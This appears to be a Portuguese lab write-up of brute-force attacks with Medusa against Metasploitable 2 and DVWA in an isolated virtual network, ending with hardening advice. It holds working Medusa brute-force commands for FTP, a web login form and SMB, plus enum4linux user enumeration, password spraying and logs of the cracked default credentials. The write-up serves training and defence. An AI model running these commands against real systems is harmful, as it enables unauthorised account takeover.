# Lab: Auditoria de Credenciais e Ataques de Força Bruta com Medusa & Kali Linux

Repositório técnico documentando a simulação de ataques de força bruta em ambiente controlado e isolado utilizando o **Medusa** no Kali Linux contra o **Metasploitable 2** e a aplicação **DVWA**.

> **Nota de Laboratório**: Testes conduzidos em ambiente virtual fechado (VirtualBox Host-Only), sem conectividade externa, para fins educacionais e validação de controles defensivos.

---

## 1. Topologia e Configuração do Ambiente

* **Atacante (Kali Linux):** `192.168.56.101` (Modo Host-Only)
* **Alvo (Metasploitable 2):** `192.168.56.102` (Modo Host-Only)
* **Rede:** `192.168.56.0/24` (Isolada de internet)

### Reconhecimento de Serviços (Nmap)
Mapeamento rápido das portas alvo para confirmar os serviços ativos:

```bash
kali@kali:~$ nmap -sV -p 21,80,139,445 192.168.56.102
```

**Output esperado:**
```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  microsoft-ds Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

---

## 2. Evidências de Execução

![Evidência de Execução no Terminal Kali](images/REF88A4001.jpg)

---

## 3. Cenários de Ataque e Resultados

### Cenário 1: Força Bruta em FTP (Porta 21)
O alvo executa o `vsftpd 2.3.4` sem limite de tentativas de login. Limitamos o ataque a 4 threads (`-t 4`) para evitar negação de serviço no daemon de FTP.

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

**Log de execução:**
```text
Medusa v2.2 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-B / Foofus Networks <jomo-b@foofus.net>

Accounting: [ftp] Host: 192.168.56.102
[-] [ftp] host: 192.168.56.102 - user: admin - pass: 123456 ... FAILED
[-] [ftp] host: 192.168.56.102 - user: root - pass: 123456 ... FAILED
[+] ACCOUNT FOUND: [ftp] host: 192.168.56.102 - user: msfadmin - pass: msfadmin (SUCCESS)
[-] [ftp] host: 192.168.56.102 - user: user - pass: 123456 ... FAILED
[+] ACCOUNT FOUND: [ftp] host: 192.168.56.102 - user: user - pass: user (SUCCESS)
Medusa finished. Found 2 valid accounts.
```

---

### Cenário 2: Força Bruta em Formulário Web (DVWA - Porta 80)
Ataque direcionado à tela de login do DVWA (nível de segurança: *Low*). O Medusa utiliza o módulo `http` interpretando a mensagem `"Login failed"` para descartar tentativas incorretas.

```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M http \
  -m FORM:"dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

**Log de execução:**
```text
Accounting: [http] Host: 192.168.56.102 - Module: FORM
[-] [http] host: 192.168.56.102 - user: admin - pass: 123456 ... FAILED
[+] ACCOUNT FOUND: [http] host: 192.168.56.102 - user: admin - pass: password (SUCCESS)
Medusa finished. Found 1 valid account.
```

---

### Cenário 3: Password Spraying & Enumeração SMB (Portas 139/445)
1. **Enumeração de usuários válidos** via sessão nula SMB:
   ```bash
   enum4linux -U 192.168.56.102
   ```
   *Identificados usuários locais: `msfadmin`, `user`, `service`, `root`.*

2. **Password Spraying** testando uma senha comum (`msfadmin`) contra todos os usuários identificados, de forma a mitigar bloqueios de conta por tentativas consecutivas no mesmo usuário:
   ```bash
   medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt
   ```

**Log de execução:**
```text
Accounting: [smbnt] Host: 192.168.56.102
[-] [smbnt] host: 192.168.56.102 - user: admin - pass: msfadmin ... FAILED
[+] ACCOUNT FOUND: [smbnt] host: 192.168.56.102 - user: msfadmin - pass: msfadmin (SUCCESS)
[-] [smbnt] host: 192.168.56.102 - user: user - pass: msfadmin ... FAILED
Medusa finished. Found 1 valid account.
```

---

## 4. Recomendações de Hardening & Mitigação

### Camada de Autenticação Geral
* **Política de Lockout**: Bloqueio de conta por 15-30 minutos após 5 tentativas falhas consecutivas.
* **Complexidade & MFA**: Exigência de senhas com mais de 12 caracteres (mistura de classes) e Segundo Fator de Autenticação (MFA/TOTP).

### Serviço FTP (Porta 21)
* Desativar FTP não cifrado; migrar para **SFTP** (SSH port 22) ou FTPS (TLS).
* Implementar **Fail2Ban** para banir IPs que falharem 3 vezes consecutivas.

### Aplicações Web (DVWA / HTTP)
* Implementar **Rate Limiting** progressivo no backend (`exponential backoff`).
* Uso de CAPTCHA após falhas sucessivas e validação rigorosa de tokens anti-CSRF por requisição.

### SMB / Redes Windows e Linux (Samba)
* Desabilitar sessões nulas (`restrict anonymous = 2` no smb.conf).
* Desativar SMBv1 e exigir assinatura de pacotes (`server signing = mandatory`).
